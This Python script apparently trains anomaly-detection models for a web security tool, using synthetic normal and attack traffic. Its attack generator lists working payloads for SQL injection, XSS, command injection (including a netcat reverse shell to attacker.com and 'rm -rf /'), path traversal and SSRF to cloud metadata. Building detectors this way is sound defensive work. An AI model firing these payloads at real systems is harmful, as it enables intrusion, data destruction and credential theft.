"""
SentinelAI ML Model Training

Train Isolation Forest and Logistic Regression models for anomaly detection.

Module 3: ML Anomaly Detection
"""

import json
import logging
import math
import os
import random
from collections import Counter
from datetime import datetime
from typing import Tuple

import joblib
import numpy as np
import pandas as pd
from sklearn.ensemble import IsolationForest
from sklearn.linear_model import LogisticRegression
from sklearn.metrics import classification_report, f1_score, precision_score, recall_score
from sklearn.model_selection import train_test_split
from sklearn.preprocessing import StandardScaler

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger("sentinelai.ml")


def calculate_entropy(text: str) -> float:
    """Calculate Shannon entropy of text."""
    if not text:
        return 0.0
    
    freq = Counter(text)
    length = len(text)
    entropy = 0.0
    
    for count in freq.values():
        p = count / length
        if p > 0:
            entropy -= p * math.log2(p)
    
    return entropy


def extract_features(request: dict) -> list[float]:
    """
    Extract 15 features from a request.
    
    Features:
    1. total_payload_length
    2. url_length
    3. body_length
    4. special_char_count
    5. shannon_entropy
    6. http_verb_encoded
    7. url_path_depth
    8. num_query_params
    9. num_unique_chars
    10. digit_ratio
    11. uppercase_ratio
    12. body_url_length_ratio
    13. content_type_encoded
    14. request_hour
    15. non_printable_ratio
    """
    path = request.get("path", "")
    query = request.get("query", "")
    body = request.get("body", "")
    method = request.get("method", "GET")
    content_type = request.get("content_type", "")
    hour = request.get("hour", 12)
    
    payload = f"{path} {query} {body}"
    
    # Calculate features
    total_length = len(payload)
    url_length = len(path) + len(query)
    body_length = len(body)
    
    special_chars = set('<>\'"`;=(){}[]|&$')
    special_count = sum(1 for c in payload if c in special_chars)
    
    entropy = calculate_entropy(payload)
    
    method_map = {"GET": 0, "POST": 1, "PUT": 2, "DELETE": 3, "PATCH": 4, "HEAD": 5, "OPTIONS": 6}
    http_verb = method_map.get(method.upper(), 7)
    
    path_depth = path.count('/')
    num_params = len(query.split('&')) if query else 0
    unique_chars = len(set(payload))
    
    digit_count = sum(1 for c in payload if c.isdigit())
    digit_ratio = digit_count / max(len(payload), 1)
    
    upper_count = sum(1 for c in payload if c.isupper())
    upper_ratio = upper_count / max(len(payload), 1)
    
    body_url_ratio = body_length / max(url_length, 1)
    
    ct_map = {
        "application/json": 0,
        "application/x-www-form-urlencoded": 1,
        "multipart/form-data": 2,
        "text/plain": 3,
        "text/html": 4,
        "application/xml": 5,
    }
    ct_encoded = next((v for k, v in ct_map.items() if k in content_type.lower()), 6)
    
    non_printable = sum(1 for c in payload if not c.isprintable() and not c.isspace())
    non_printable_ratio = non_printable / max(len(payload), 1)
    
    return [
        float(total_length),
        float(url_length),
        float(body_length),
        float(special_count),
        entropy,
        float(http_verb),
        float(path_depth),
        float(num_params),
        float(unique_chars),
        digit_ratio,
        upper_ratio,
        body_url_ratio,
        float(ct_encoded),
        float(hour),
        non_printable_ratio,
    ]


def generate_normal_traffic(n_samples: int = 10000) -> list[dict]:
    """Generate synthetic normal traffic samples."""
    samples = []
    
    # Normal paths
    paths = [
        "/", "/home", "/about", "/contact", "/products", "/services",
        "/api/users", "/api/products", "/api/orders", "/api/search",
        "/blog", "/blog/post-1", "/blog/post-2", "/news", "/faq",
        "/login", "/register", "/profile", "/settings", "/dashboard",
    ]
    
    # Normal query patterns
    query_patterns = [
        "", "page=1", "sort=date", "q=search+term", "id=123",
        "page=1&limit=10", "category=electronics", "filter=active",
        "offset=0&limit=20", "search=product+name",
    ]
    
    # Normal user agents
    user_agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)",
        "Mozilla/5.0 (Linux; Android 11; SM-G991B)",
    ]
    
    for _ in range(n_samples):
        path = random.choice(paths)
        query = random.choice(query_patterns)
        method = random.choices(["GET", "POST"], weights=[0.8, 0.2])[0]
        
        body = ""
        content_type = ""
        if method == "POST":
            body = json.dumps({"name": "John", "email": "john@example.com", "action": "submit"})
            content_type = "application/json"
        
        samples.append({
            "path": path,
            "query": query,
            "body": body,
            "method": method,
            "content_type": content_type,
            "hour": random.randint(0, 23),
            "user_agent": random.choice(user_agents),
            "label": 0,  # Normal
        })
    
    return samples


def generate_attack_traffic(n_samples: int = 2000) -> list[dict]:
    """Generate synthetic attack traffic samples."""
    samples = []
    
    # SQL Injection payloads
    sql_payloads = [
        "' OR '1'='1", "' OR 1=1--", "'; DROP TABLE users;--",
        "' UNION SELECT * FROM users--", "1' AND '1'='1",
        "admin'--", "' OR ''='", "1; SELECT * FROM passwords",
        "' UNION SELECT username, password FROM users--",
        "'; INSERT INTO users VALUES('hacker','password');--",
    ]
    
    # XSS payloads
    xss_payloads = [
        "<script>alert('XSS')</script>", "<img src=x onerror=alert(1)>",
        "javascript:alert(1)", "<svg onload=alert(1)>",
        "<body onload=alert('XSS')>", "\"><script>alert(1)</script>",
        "'-alert(1)-'", "<iframe src='javascript:alert(1)'>",
    ]
    
    # Command injection payloads
    cmd_payloads = [
        "; ls -la", "| whoami", "&& cat /etc/passwd",
        "`id`", "$(whoami)", "; rm -rf /",
        "| nc -e /bin/sh attacker.com 4444",
    ]
    
    # Path traversal payloads
    path_payloads = [
        "../../../etc/passwd", "..\\..\\..\\windows\\system32\\config\\sam",
        "....//....//....//etc/passwd", "%2e%2e%2f%2e%2e%2f",
    ]
    
    # SSRF payloads
    ssrf_payloads = [
        "http://localhost/admin", "http://127.0.0.1:22",
        "http://169.254.169.254/latest/meta-data/",
        "file:///etc/passwd", "gopher://localhost:6379/",
    ]
    
    all_attacks = [
        (sql_payloads, "sql"),
        (xss_payloads, "xss"),
        (cmd_payloads, "cmd"),
        (path_payloads, "path"),
        (ssrf_payloads, "ssrf"),
    ]
    
    samples_per_type = n_samples // len(all_attacks)
    
    for payloads, attack_type in all_attacks:
        for _ in range(samples_per_type):
            payload = random.choice(payloads)
            
            # Randomly place payload in path, query, or body
            location = random.choice(["path", "query", "body"])
            
            sample = {
                "path": "/api/search" if location != "path" else f"/api/search/{payload}",
                "query": f"q={payload}" if location == "query" else "",
                "body": json.dumps({"input": payload}) if location == "body" else "",
                "method": random.choice(["GET", "POST"]),
                "content_type": "application/json" if location == "body" else "",
                "hour": random.randint(0, 23),
                "user_agent": random.choice(["sqlmap/1.4", "nikto", "Mozilla/5.0"]),
                "label": 1,  # Attack
            }
            samples.append(sample)
    
    return samples


def train_models(
    output_dir: str = ".",
    n_normal: int = 10000,
    n_attack: int = 2000,
) -> Tuple[float, float, float]:
    """
    Train Isolation Forest and Logistic Regression models.
    
    Args:
        output_dir: Directory to save models
        n_normal: Number of normal samples to generate
        n_attack: Number of attack samples to generate
        
    Returns:
        Tuple of (precision, recall, f1_score)
    """
    logger.info("Generating training data...")
    
    # Generate data
    normal_samples = generate_normal_traffic(n_normal)
    attack_samples = generate_attack_traffic(n_attack)
    
    all_samples = normal_samples + attack_samples
    random.shuffle(all_samples)
    
    # Extract features
    logger.info("Extracting features...")
    X = np.array([extract_features(s) for s in all_samples])
    y = np.array([s["label"] for s in all_samples])
    
    # Split data
    X_train, X_test, y_train, y_test = train_test_split(
        X, y, test_size=0.2, random_state=42, stratify=y
    )
    
    # Scale features
    logger.info("Scaling features...")
    scaler = StandardScaler()
    X_train_scaled = scaler.fit_transform(X_train)
    X_test_scaled = scaler.transform(X_test)
    
    # Train Isolation Forest (unsupervised)
    logger.info("Training Isolation Forest...")
    iso_forest = IsolationForest(
        n_estimators=100,
        contamination=0.05,
        random_state=42,
        n_jobs=-1,
    )
    iso_forest.fit(X_train_scaled)
    
    # Train Logistic Regression (supervised)
    logger.info("Training Logistic Regression...")
    lr_model = LogisticRegression(
        max_iter=1000,
        random_state=42,
        class_weight="balanced",
    )
    lr_model.fit(X_train_scaled, y_train)
    
    # Evaluate
    logger.info("Evaluating models...")
    
    # Isolation Forest: -1 = anomaly, 1 = normal
    if_predictions = iso_forest.predict(X_test_scaled)
    if_predictions = np.where(if_predictions == -1, 1, 0)  # Convert to binary
    
    # Logistic Regression
    lr_predictions = lr_model.predict(X_test_scaled)
    
    # Ensemble: attack if either model flags it
    ensemble_predictions = np.logical_or(if_predictions, lr_predictions).astype(int)
    
    precision = precision_score(y_test, ensemble_predictions)
    recall = recall_score(y_test, ensemble_predictions)
    f1 = f1_score(y_test, ensemble_predictions)
    
    logger.info(f"\nEnsemble Model Metrics:")
    logger.info(f"  Precision: {precision:.4f}")
    logger.info(f"  Recall: {recall:.4f}")
    logger.info(f"  F1 Score: {f1:.4f}")
    
    print("\nClassification Report (Logistic Regression):")
    print(classification_report(y_test, lr_predictions, target_names=["Normal", "Attack"]))
    
    # Save models
    logger.info(f"Saving models to {output_dir}...")
    
    os.makedirs(output_dir, exist_ok=True)
    
    joblib.dump(iso_forest, os.path.join(output_dir, "model.joblib"))
    joblib.dump(lr_model, os.path.join(output_dir, "lr_model.joblib"))
    joblib.dump(scaler, os.path.join(output_dir, "scaler.joblib"))
    
    # Save metadata
    metadata = {
        "version": "1.0.0",
        "trained_at": datetime.now().isoformat(),
        "training_samples": len(all_samples),
        "normal_samples": n_normal,
        "attack_samples": n_attack,
        "precision": precision,
        "recall": recall,
        "f1_score": f1,
        "features": [
            "total_payload_length", "url_length", "body_length",
            "special_char_count", "shannon_entropy", "http_verb_encoded",
            "url_path_depth", "num_query_params", "num_unique_chars",
            "digit_ratio", "uppercase_ratio", "body_url_length_ratio",
            "content_type_encoded", "request_hour", "non_printable_ratio",
        ],
    }
    
    with open(os.path.join(output_dir, "model_metadata.json"), "w") as f:
        json.dump(metadata, f, indent=2)
    
    logger.info("Training complete!")
    
    return precision, recall, f1


if __name__ == "__main__":
    import sys
    
    output_dir = sys.argv[1] if len(sys.argv) > 1 else "."
    
    train_models(output_dir=output_dir)
